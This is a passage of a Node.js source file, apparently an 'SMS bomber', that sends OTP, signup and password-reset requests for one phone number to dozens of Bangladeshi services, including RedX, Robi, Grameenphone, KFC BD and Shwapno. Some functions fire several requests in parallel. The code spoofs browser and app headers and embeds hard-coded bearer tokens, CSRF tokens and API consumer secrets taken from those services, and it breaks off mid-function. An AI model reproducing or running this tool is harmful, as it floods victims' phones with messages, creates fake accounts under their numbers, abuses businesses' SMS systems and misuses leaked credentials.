const express = require("express");
const axios = require("axios");
const crypto = require("crypto");

const app = express();

function randomString(length = 8) {
  const chars = "abcdefghijklmnopqrstuvwxyz0123456789";
  let out = "";
  for (let i = 0; i < length; i++) {
    out += chars[Math.floor(Math.random() * chars.length)];
  }
  return out;
}

function randomAlpha(length = 8) {
  const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz";
  let out = "";
  for (let i = 0; i < length; i++) {
    out += chars[Math.floor(Math.random() * chars.length)];
  }
  return out;
}

function randomName() {
  const firstNames = ["John", "Riyaz", "Sarah", "Michael", "Emma"];
  const lastNames = ["Smith", "Ahmed", "Khan", "Doe", "Patel"];
  const f = firstNames[Math.floor(Math.random() * firstNames.length)];
  const l = lastNames[Math.floor(Math.random() * lastNames.length)];
  return `${f} ${l}`;
}

async function safeRequest(name, config) {
  try {
    const res = await axios({
      timeout: 8000,
      validateStatus: () => true,
      ...config,
    });
    const responseText =
      typeof res.data === "string" ? res.data : JSON.stringify(res.data);
    return {
      api: name,
      status: res.status,
      response: responseText,
    };
  } catch (err) {
    return {
      api: name,
      status: "error",
      error: err.message || String(err),
    };
  }
}

// RedX
async function hitApi1(phone) {
  return safeRequest("api1_redx", {
    method: "POST",
    url: "https://api.redx.com.bd/v1/user/signup",
    data: { name: phone, service: "redx", phoneNumber: phone },
    headers: { "Content-Type": "application/json" },
  });
}

// KhaasFood (2 Steps)
async function hitApi2(phone) {
  const url = "https://www.khaasfood.com/wp-admin/admin-ajax.php";
  const csrf = "9d9d08e6e5";
  const headers = {
    accept: "application/json, text/javascript, */*; q=0.01",
    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
    origin: "https://www.khaasfood.com",
    referer: "https://www.khaasfood.com/",
    "x-requested-with": "XMLHttpRequest",
    "user-agent": "Mozilla/5.0",
  };

  const data1 = new URLSearchParams({
    mobileNo: phone,
    countrycode: "+880",
    csrf,
    login: "1",
    json: "1",
    action: "digits_check_mob",
  });

  const data2 = new URLSearchParams({
    mobileNo: phone,
    digits_reg_mail: phone,
    dig_nounce: csrf,
    action: "digits_check_mob",
    login: "2",
    countrycode: "+880",
    digregcode: "+880",
    digregcode2: "+880",
    digits: "1",
    dtype: "2",
    json: "1",
    csrf,
  });

  const [step1, step2] = await Promise.all([
    safeRequest("api2_khaasfood_step1", { method: "POST", url, data: data1, headers }),
    safeRequest("api2_khaasfood_step2", { method: "POST", url, data: data2, headers }),
  ]);

  return { api: "api2_khaasfood", step1, step2 };
}

// KhaasFood (api2_2 variant)
async function hitApi2_2(phone) {
  const url = "https://www.khaasfood.com/wp-admin/admin-ajax.php";
  const csrf = "9d9d08e6e5";
  const headers1 = {
    accept: "application/json, text/javascript, */*; q=0.01",
    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
    origin: "https://www.khaasfood.com",
    referer: "https://www.khaasfood.com/",
    "x-requested-with": "XMLHttpRequest",
    "user-agent": "Mozilla/5.0",
  };
  const headers2 = {
    accept: "*/*",
    origin: "https://www.khaasfood.com",
    referer: "https://www.khaasfood.com/",
    "x-requested-with": "XMLHttpRequest",
    "user-agent": "Mozilla/5.0",
  };

  const data1 = new URLSearchParams({
    mobileNo: phone,
    countrycode: "+880",
    csrf,
    login: "1",
    json: "1",
    action: "digits_check_mob",
  });

  const postData2 = {
    mobileNo: phone,
    digits_reg_mail: phone,
    dig_nounce: csrf,
    action: "digits_check_mob",
    login: "2",
    countrycode: "+880",
    digregcode: "+880",
    digregcode2: "+880",
    digits: "1",
    dtype: "2",
    json: "1",
    csrf,
  };

  const [step1, step2] = await Promise.all([
    safeRequest("api2_2_khaasfood_step1", { method: "POST", url, data: data1, headers: headers1 }),
    safeRequest("api2_2_khaasfood_step2", { method: "POST", url, data: postData2, headers: headers2 }),
  ]);

  return { api: "api2_2_khaasfood", step1, step2 };
}

// Bioscope
async function hitApi3(phone) {
  return safeRequest("api3_bioscope", {
    method: "POST",
    url: "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en",
    data: { number: `+88${phone}` },
    headers: {
      accept: "application/json",
      "content-type": "application/json",
      origin: "https://www.bioscopeplus.com",
      referer: "https://www.bioscopeplus.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Bikroy
async function hitApi4(phone) {
  return safeRequest("api4_bikroy", {
    method: "GET",
    url: `https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=${encodeURIComponent(phone)}`,
    headers: {
      accept: "application/json, text/plain, */*",
      "application-name": "web",
      referer: "https://bikroy.com/en?login-modal=true&redirect-url=/en",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Bikroy (api4_2 variant with full headers)
async function hitApi4_2(phone) {
  return safeRequest("api4_2_bikroy", {
    method: "GET",
    url: `https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=${encodeURIComponent(phone)}`,
    headers: {
      accept: "application/json, text/plain, */*",
      "accept-language": "en",
      "application-name": "web",
      priority: "u=1, i",
      referer: "https://bikroy.com/en?login-modal=true&redirect-url=/en",
      "sec-ch-ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    },
  });
}

// Proiojon
async function hitApi5(phone) {
  return safeRequest("api5_proiojon", {
    method: "POST",
    url: "https://billing.proiojon.com/api/v1/auth/sign-up",
    data: {
      name: randomString(10),
      phone,
      email: `${randomString(12)}@gmail.com`,
      password: "password123",
      ref_code: "",
    },
    headers: {
      accept: "*/*",
      authorization: "Bearer null",
      "content-type": "application/json; charset=UTF-8",
      origin: "https://proiojon.com",
      referer: "https://proiojon.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// BeautyBooth (api6)
async function hitApi6(phone) {
  return safeRequest("api6_beautybooth", {
    method: "POST",
    url: "https://admin.beautybooth.com.bd/api/v2/auth/signup",
    data: { phone },
    headers: {
      "User-Agent": "Dart/2.19 (dart:io)",
      Accept: "application/json",
      "Accept-Encoding": "gzip",
      "Content-Type": "application/json; charset=utf-8",
    },
  });
}

// Medha
async function hitApi7(phone) {
  return safeRequest("api7_medha", {
    method: "POST",
    url: "https://developer.medha.info/api/send-otp",
    data: { phone: `880${phone.replace(/^0+/, "")}`, is_register: "1" },
    headers: {
      "User-Agent": "Dart/3.2 (dart:io)",
      "content-type": "application/json; charset=utf-8",
      authorization: "Bearer",
    },
  });
}

// DeeptoPlay (api8)
async function hitApi8(phone) {
  return safeRequest("api8_deeptoplay", {
    method: "POST",
    url: "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en",
    data: { number: `+88${phone}` },
    headers: {
      accept: "application/json",
      "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      authorization: "",
      "cache-control": "no-cache",
      "content-type": "application/json",
      origin: "https://www.deeptoplay.com",
      pragma: "no-cache",
      priority: "u=1, i",
      referer: "https://www.deeptoplay.com/",
      "sec-ch-ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    },
  });
}

// Robi
async function hitApi9(phone) {
  return safeRequest("api9_robi", {
    method: "POST",
    url: "https://webapi.robi.com.bd/v1/send-otp",
    data: { phone_number: phone, type: "doorstep" },
    headers: {
      Authorization:
        "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTY5MjY0MjcyOCwibmJmIjoxNjkyNjQyNzI4LCJleHAiOjE2OTI2NDYzMjgsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.5xbPa1JiodXeIST6v9c0f_4thF6tTBzaLLfuHlN7NSc",
      "Content-Type": "application/json",
    },
  });
}

// Arogga (Web)
async function hitApi10(phone) {
  const form = new URLSearchParams({ mobile: phone, fcmToken: "", referral: "" });
  return safeRequest("api10_arogga_web", {
    method: "POST",
    url: "https://api.arogga.com/auth/v1/sms/send/?f=web&b=Chrome&v=122.0.0.0&os=Windows&osv=10",
    data: form,
    headers: {
      accept: "*/*",
      "content-type": "application/x-www-form-urlencoded",
      origin: "https://www.arogga.com",
      referer: "https://www.arogga.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Cinematic (MyGP)
async function hitApi11(phone) {
  return safeRequest("api11_cinematic", {
    method: "POST",
    url: `https://api.mygp.cinematic.mobi/api/v1/send-common-otp/wap/${encodeURIComponent(phone)}`,
    data: {
      headers: {
        "Content-Type": "application/json",
        "Access-Control-Allow-Origin": "*",
        Authorization: "Bearer 1pake4mh5ln64h5t26kpvm3iri",
      },
    },
    headers: {
      Accept: "application/json, text/plain, */*",
      "Content-Type": "application/json;charset=UTF-8",
      Origin: "https://cinematic.mobi",
      Referer: "https://cinematic.mobi/",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// BDStall
async function hitApi12(phone) {
  const form = new URLSearchParams({
    UserTypeID: "2",
    RequestType: "1",
    Name: "Md",
    Mobile: phone,
  });
  return safeRequest("api12_bdstall", {
    method: "POST",
    url: "https://www.bdstall.com/userRegistration/save_otp_info/",
    data: form,
    headers: { "Content-Type": "application/x-www-form-urlencoded" },
  });
}

// Sheba AccountKit
async function hitApi15(phone) {
  const appId = "8329815A6D1AE6DD";
  const tokenStep = await safeRequest("api15_sheba_token", {
    method: "GET",
    url: `https://accounts.sheba.xyz/api/v1/accountkit/generate/token?app_id=${appId}`,
  });

  let apiToken = "";
  try {
    apiToken = JSON.parse(tokenStep.response || "{}").token || "";
  } catch (_) {}

  const otpStep = await safeRequest("api15_sheba_otp", {
    method: "POST",
    url: "https://accountkit.sheba.xyz/api/shoot-otp",
    data: { mobile: `+88${phone}`, app_id: appId, api_token: apiToken },
    headers: { "Content-Type": "application/json" },
  });

  return { api: "api15_sheba", token_step: tokenStep, otp_step: otpStep };
}

// Shikho (api19)
async function hitApi19(phone) {
  return safeRequest("api19_shikho", {
    method: "POST",
    url: "https://api.shikho.com/auth/v2/send/sms",
    data: {
      phone,
      type: "student",
      auth_type: "signup",
      vendor: "shikho",
    },
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0",
      Accept: "application/json, text/plain, */*",
      "Accept-Language": "en-US,en;q=0.5",
      "Content-Type": "application/json",
      Origin: "https://app.shikho.com",
      Referer: "https://app.shikho.com/",
      "Sec-Fetch-Dest": "empty",
      "Sec-Fetch-Mode": "cors",
      "Sec-Fetch-Site": "same-site",
    },
  });
}

// Circle Reseller
async function hitApi20(phone) {
  return safeRequest("api20_circle", {
    method: "POST",
    url: "https://reseller.circle.com.bd/api/v2/auth/signup",
    data: {
      name: `+88${phone}`,
      email_or_phone: `+88${phone}`,
      password: "123456",
      password_confirmation: "123456",
      register_by: "phone",
    },
    headers: {
      "User-Agent": "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.0; Trident/4.0)",
      "Content-Type": "application/json",
    },
  });
}

// BDTickets (api21)
async function hitApi21(phone) {
  return safeRequest("api21_bdtickets", {
    method: "POST",
    url: "https://api.bdtickets.com:20100/v1/auth",
    data: {
      createUserCheck: true,
      phoneNumber: `+88${phone}`,
      applicationChannel: "WEB_APP",
    },
    headers: {
      accept: "application/json, text/plain, */*",
      "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      "cache-control": "no-cache",
      "content-type": "application/json",
      origin: "https://bdtickets.com",
      pragma: "no-cache",
      priority: "u=1, i",
      referer: "https://bdtickets.com/",
      "sec-ch-ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    },
  });
}

// RFL Best Buy (api23)
async function hitApi23(phone) {
  return safeRequest("api23_rflbestbuy", {
    method: "POST",
    url: "https://rflbestbuy.com/api/login/?lang_code=en&currency_code=BDT",
    data: {
      company_id: "26",
      password2: "Riyaz@123",
      currency_code: "BDT",
      user_type: "C",
      email: `${phone}@gmail.com`,
      g_id: "",
      lang_code: "en",
      operating_system: "Android",
      otp_verify: false,
      password1: "Riyaz@123",
      phone,
      storefront_id: "3",
    },
    headers: {
      Authorization:
        "Bearer bWlzNTdAcHJhbmdyb3VwLmNvbTpJWE94N1NVUFYwYUE0Rjg4Nmg4bno5V2I2STUzNTNBQQ==",
      "Content-Type": "application/json",
      "Accept-Encoding": "gzip",
      "User-Agent": "okhttp/4.2.2",
    },
  });
}

// Chorki (api24)
async function hitApi24(phone) {
  return safeRequest("api24_chorki", {
    method: "POST",
    url: "https://api-dynamic.chorki.com/v1/auth/login?country=BD&platform=mobile",
    data: { number: phone },
    headers: {
      "User-Agent": "Chorki/2.0.33 (Android 13; GM1917; GM1917; arm64-v8a)",
      Accept: "application/json",
      "Content-Type": "application/json",
    },
  });
}

// HishabExpress (api25)
async function hitApi25(phone) {
  const formData = new URLSearchParams({
    msisdn: phone,
    hash: "Hello",
  });
  return safeRequest("api25_hishabexpress", {
    method: "POST",
    url: "https://api.hishabexpress.com/login/status",
    data: formData,
    headers: {
      "user-agent": "Dart/2.19 (dart:io)",
      "Content-Type": "application/x-www-form-urlencoded",
    },
  });
}

// Chorcha
async function hitApi26(phone) {
  return safeRequest("api26_chorcha", {
    method: "GET",
    url: `https://mujib.chorcha.net/auth/check?phone=${encodeURIComponent(phone)}`,
    headers: { accept: "*/*", "x-chorcha-mode": "prod", "x-chorcha-platform": "web" },
  });
}

// Wafilife (api27)
async function hitApi27(phone) {
  return safeRequest("api27_wafilife", {
    method: "GET",
    url: `https://m-backend.wafilife.com/wp-json/wc/v2/send-otp?p=${encodeURIComponent(phone)}&consumer_key=ck_e8c5b4a69729dd913dce8be03d7878531f6511ff&consumer_secret=cs_f866e5c6543065daa272504c2eea71044579cff3`,
  });
}

// Robi Account Register OTP (api28)
async function hitApi28(phone) {
  return safeRequest("api28_robi_register", {
    method: "POST",
    url: "https://webapi.robi.com.bd/v1/account/register/otp",
    data: { phone_number: phone },
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0",
      "X-CSRF-TOKEN":
        "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTY4MTQ3MjU5NiwibmJmIjoxNjgxNDcyNTk2LCJleHAiOjE2ODE0NzYxOTYsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.-k1ByaD69rmEy1NXzEIT08fJvZ9c6OysjmaQfe8hEz0",
      Authorization:
        "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTY4MTQ3MjU5NiwibmJmIjoxNjgxNDcyNTk2LCJleHAiOjE2ODE0NzYxOTYsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.-k1ByaD69rmEy1NXzEIT08fJvZ9c6OysjmaQfe8hEz0",
      "Content-Type": "application/json",
    },
  });
}

// Chardike
async function hitApi29(phone) {
  return safeRequest("api29_chardike", {
    method: "POST",
    url: "https://api.chardike.com/api/otp/send",
    data: { phone, otp_type: "login" },
    headers: {
      accept: "*/*",
      "content-type": "application/json",
      origin: "https://chardike.com",
      referer: "https://chardike.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

function hitApplink(name, phone) {
  return safeRequest(name, {
    method: "POST",
    url: "https://apps.applink.com.bd/appstore-v4-server/login/otp/request",
    data: { msisdn: `88${phone}` },
    headers: {
      Accept: "*/*",
      "Content-Type": "application/json",
      Origin: "https://applink.com.bd",
      Referer: "https://applink.com.bd/",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

function hitSalextra(name, phone) {
  const formData = new URLSearchParams({
    username: phone,
    loginType: "MOBILE",
    __RequestVerificationToken:
      "CfDJ8LiTcoRywYZJiSdmMqGF8TUqJw9C6KMdGm1h66OVTdHacNf0PM5Ejsmu_DNPddqz7Sk-XUyXwxIyHALKpZ5bn1jwr9l-9IzOmASY_Z3cKb2mndEZn3KyLqq80U8QyitKCPtmt1zxxiMWd_970_jfTmg",
  });
  return safeRequest(name, {
    method: "POST",
    url: "https://salextra.com.bd/customer/checkusernameavailabilityonregistration",
    data: formData,
    headers: {
      accept: "application/json, text/javascript, */*; q=0.01",
      "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
      origin: "https://salextra.com.bd",
      referer: "https://salextra.com.bd/register?returnUrl=%2F",
      "x-requested-with": "XMLHttpRequest",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

function hitOsudpotro(name, phone) {
  return safeRequest(name, {
    method: "POST",
    url: "https://api.osudpotro.com/api/v1/users/send_otp",
    data: { mobile: `+88-${phone}`, deviceToken: "app", language: "bn", os: "android" },
    headers: {
      "Content-Type": "application/json",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0",
    },
  });
}

// Grameenphone GPay
async function hitApi31(phone) {
  return safeRequest("api31_gpay", {
    method: "POST",
    url: "https://gpayapp.grameenphone.com/prod_mfs/sub/user/checksignup",
    data: { deviceId: `35${phone}30`, msisdn: phone, tran_type: "OTPREQSIGNUP" },
    headers: { "Content-Type": "application/json" },
  });
}

async function hitApi32(phone) {
  return hitApplink("api32_applink", phone);
}

async function hitApi32_2(phone) {
  return hitApplink("api32_2_applink", phone);
}

// Priyo Shikkhaloy
async function hitApi33(phone) {
  return safeRequest("api33_priyoshikkhaloy", {
    method: "POST",
    url: "https://app.priyoshikkhaloy.com/api/user/register-login.php",
    data: new URLSearchParams({ mobile: phone }),
    headers: {
      "User-Agent": "okhttp/4.11.0",
      "Content-Type": "application/x-www-form-urlencoded",
    },
  });
}

async function hitApi35(phone) {
  return hitSalextra("api35_salextra", phone);
}

async function hitApi35_2(phone) {
  return hitSalextra("api35_2_salextra", phone);
}

// Sundora
async function hitApi36(phone) {
  const formattedPhone = phone.startsWith("0") ? `+880${phone.slice(1)}` : `+88${phone}`;
  return safeRequest("api36_sundora", {
    method: "POST",
    url: "https://api.sundora.com.bd/api/user/customer/",
    data: {
      customer: {
        email: `kgjkgjgg${phone}@gmail.com`,
        password: "#bUV?'3*N#7N}.g",
        password_confirmation: "#bUV?'3*N#7N}.g",
        phone: formattedPhone,
        draft_order_id: null,
        first_name: "sdfgfd",
        last_name: "fgfd",
        note: { birthday: "", gender: "male" },
        withTimeout: true,
        newsletter_email: true,
        newsletter_sms: true,
      },
    },
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 8.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
      Accept: "application/json, text/plain, */*",
      Referer: "https://sundora.com.bd/",
      "My-Location": "BD",
      "Content-Type": "application/json",
      Origin: "https://sundora.com.bd",
    },
  });
}

// MyGP Cinematic OTP
async function hitApi37(phone) {
  return safeRequest("api37_mygp_otp", {
    method: "POST",
    url: `https://api.mygp.cinematic.mobi/api/v1/otp/88${encodeURIComponent(phone)}/SBENT_3GB7D`,
    data: {
      accessinfo: {
        access_token: "K165S6V6q4C6G7H0y9C4f5W7t5YeC6",
        referenceCode: "20190827042622",
      },
    },
    headers: {
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/109.0",
      "Content-Type": "application/json",
    },
  });
}

// Meena Bazar
async function hitApi41(phone) {
  return safeRequest("api41_meenabazar", {
    method: "POST",
    url: `https://meenabazardev.com/api/mobile/front/send/otp?CellPhone=${encodeURIComponent(phone)}&type=login`,
    headers: {
      "User-Agent": "Dart/3.2 (dart:io)",
      "content-type": "application/json",
    },
  });
}

// Iqra Live
async function hitApi43(phone) {
  return safeRequest("api43_iqralive", {
    method: "GET",
    url: `http://apibeta.iqra-live.com/api/v1/sent-otp/${encodeURIComponent(phone)}`,
  });
}

// RedX Alt
async function hitApi46(phone) {
  return safeRequest("api46_redx_alt", {
    method: "POST",
    url: "https://api.redx.com.bd/v1/user/signup",
    data: { name: phone, phoneNumber: phone, service: "redx" },
    headers: { "Content-Type": "application/json" },
  });
}

// Ultimate Organic Life
async function hitApi49(phone) {
  const [registerStep, forgetPasswordStep] = await Promise.all([
    safeRequest("api49_register", {
      method: "POST",
      url: "https://ultimateasiteapi.com/api/register-customer",
      data: {
        customer_name: "hu",
        customer_password: "12345678",
        customer_password_confirmation: "12345678",
        customer_email: `${phone}hu@gmail.com`,
        customer_contact: phone,
        customer_dob: "2000-01-02",
        customer_gender: "male",
      },
      headers: { "Content-Type": "application/json" },
    }),
    safeRequest("api49_forget_password", {
      method: "POST",
      url: "https://ultimateasiteapi.com/api/forget-customer-password",
      data: { user_input: phone },
      headers: {
        accept: "application/json",
        "content-type": "application/json",
        origin: "https://ultimateorganiclife.com",
        referer: "https://ultimateorganiclife.com/",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
      },
    }),
  ]);
  return { api: "api49_ultimate", register_step: registerStep, forget_password_step: forgetPasswordStep };
}

// KFC BD
async function hitApi52(phone) {
  return safeRequest("api52_kfcbd", {
    method: "POST",
    url: "https://api.kfcbd.com/register",
    data: {
      id: null,
      name: "Sojib khane",
      email: `monirk2ib+${randomAlpha(8)}@gmail.com`,
      mobile: phone,
      address: null,
      device_token:
        "dLvYmVLqT02A_ZAFsFa8gJ:APA91bHC8CtSoO-TaN-NFm4obg10-Blc1vji2lbq82KbIyEGsXobCa8hZs-XbWjyTYnLE7KgYDRWKdteBgU6zvixuYG-vV4aGCEvkItCk6DiXYKVvd_ecWxqraqX6vyYJMfWDWDeF1EG",
      token: null,
      dob: "",
      otp: null,
    },
    headers: {
      "User-Agent": "Dart/3.1 (dart:io)",
      "Content-Type": "application/json",
    },
  });
}

// Grameenphone Offer OTP
async function hitApi53(phone) {
  return safeRequest("api53_gp_offer", {
    method: "POST",
    url: "https://bkwebsitethc.grameenphone.com/api/v1/offer/send_otp",
    data: { msisdn: phone },
    headers: {
      Accept: "application/json, text/plain, */*",
      "Content-Type": "application/json",
      Origin: "https://www.grameenphone.com",
      Referer: "https://www.grameenphone.com/",
      lang: "en",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Eonbazar (api54)
async function hitApi54(phone) {
  const randName = randomAlpha(8).toLowerCase();
  const capName = randName.charAt(0).toUpperCase() + randName.slice(1);
  const email = `${randomAlpha(10)}${Math.floor(1000 + Math.random() * 9000)}@gmail.com`;
  const trimMobile = phone.replace(/^0+/, "");

  const [registerStep, loginOtpStep] = await Promise.all([
    safeRequest("api54_eonbazar_register", {
      method: "POST",
      url: "https://app.eonbazar.com/api/auth/register",
      data: {
        mobile: phone,
        name: capName,
        password: "Soji12345",
        email,
      },
      headers: {
        "User-Agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        "Content-Type": "application/json",
        carttoken: "5d7bcfdb-27ae-453f-a4b9-6cf94da73032",
        ordersource: "web",
        origin: "https://eonbazar.com",
        referer: "https://eonbazar.com/",
        "sec-ch-ua": '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "x-requested-with": "XMLHttpRequest",
      },
    }),
    safeRequest("api54_eonbazar_login_otp", {
      method: "POST",
      url: "https://app.eonbazar.com/api/auth/login",
      data: {
        method: "otp",
        mobile: trimMobile,
      },
      headers: {
        accept: "*/*",
        "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
        "cache-control": "no-cache",
        carttoken: "6c2f5732-65f7-461d-be7e-5dc887af6d37",
        "content-type": "application/json",
        origin: "https://eonbazar.com",
        pragma: "no-cache",
        priority: "u=1, i",
        referer: "https://eonbazar.com/",
        "sec-ch-ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
      },
    }),
  ]);

  return { api: "api54_eonbazar", register_step: registerStep, login_otp_step: loginOtpStep };
}

// Eat-Z
async function hitApi55(phone) {
  return safeRequest("api55_eatz", {
    method: "POST",
    url: "https://api.eat-z.com/auth/customer/app-connect",
    data: { username: `+880${phone.replace(/^0+/, "")}` },
    headers: {
      "User-Agent": "okhttp/4.12.0",
      Accept: "application/json",
      "x-eatz-apiclient": "ANDROID",
      "content-type": "application/json; charset=UTF-8",
    },
  });
}

async function hitApi56(phone) {
  return hitOsudpotro("api56_osudpotro", phone);
}

async function hitApi56_2(phone) {
  return hitOsudpotro("api56_2_osudpotro", phone);
}

// Kormi24
async function hitApi57(phone) {
  return safeRequest("api57_kormi24", {
    method: "POST",
    url: "https://api.kormi24.com/graphql",
    data: {
      operationName: "sendOTP",
      variables: {
        type: 1,
        mobile: phone,
        additional: JSON.stringify({ user_agent: "web", mobile: phone }),
        hash: "c3275518789fb74ac6cc30ce030afbf0bdff578579e2fb64571e63f5b2680180",
      },
      query:
        "mutation sendOTP($mobile: String!, $type: Int!, $additional: String, $hash: String!) { sendOTP(mobile: $mobile, type: $type, additional: $additional, hash: $hash) { status message __typename } }",
    },
    headers: {
      accept: "*/*",
      authorization: "tok",
      "content-type": "application/json",
      origin: "https://www.kormi24.com",
      referer: "https://www.kormi24.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Grameenphone WebLogin OTP (5x)
async function hitApi58(phone) {
  const url = "https://weblogin.grameenphone.com/backend/api/v1/otp";
  const headers = {
    Accept: "application/json, text/plain, */*",
    "Content-Type": "application/json",
    Origin: "https://weblogin.grameenphone.com",
    Referer: "https://weblogin.grameenphone.com/?referrer=https://www.grameenphone.com/flexi-plan/",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
  };
  const responses = await Promise.all(
    Array.from({ length: 5 }, (_, i) =>
      safeRequest(`api58_gp_weblogin_${i + 1}`, { method: "POST", url, data: { msisdn: phone }, headers })
    )
  );
  return { api: "api58_gp_weblogin_x5", responses };
}

// Shwapno
async function hitApi59(phone) {
  return safeRequest("api59_shwapno", {
    method: "POST",
    url: "https://www.shwapno.com/api/auth",
    data: { phoneNumber: `+88${phone}` },
    headers: {
      accept: "*/*",
      "content-type": "application/json",
      origin: "https://www.shwapno.com",
      referer: "https://www.shwapno.com/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Quizgiri (api60)
async function hitApi60(phone) {
  return safeRequest("api60_quizgiri", {
    method: "POST",
    url: "https://developer.quizgiri.xyz:443/api/v2.0/send-otp",
    data: {
      phone,
      country_code: "+880",
    },
    headers: {
      "Content-Type": "application/json",
    },
  });
}

// MyBL
async function hitApi61(phone) {
  return safeRequest("api61_mybl", {
    method: "POST",
    url: "https://myblapi.banglalink.net/api/v1/send-otp",
    data: { phone },
    headers: { "Content-Type": "application/json" },
  });
}

// Walton Plaza (api62)
async function hitApi62(phone) {
  return safeRequest("api62_waltonplaza", {
    method: "POST",
    url: "https://api.waltonplaza.com.bd/graphql",
    data: {
      operationName: "createCustomerOtp",
      variables: {
        auth: {
          countryCode: "880",
          deviceUuid: "998283c0-622a-11ee-84c0-190466a47baa",
          phone,
        },
        device: null,
      },
      query:
        "mutation createCustomerOtp($auth: CustomerAuthInput!, $device: DeviceInput) { createCustomerOtp(auth: $auth, device: $device) { message result { id __typename } statusCode __typename } }",
    },
    headers: {
      "Content-Type": "application/json",
    },
  });
}

// PBS
async function hitApi63(phone) {
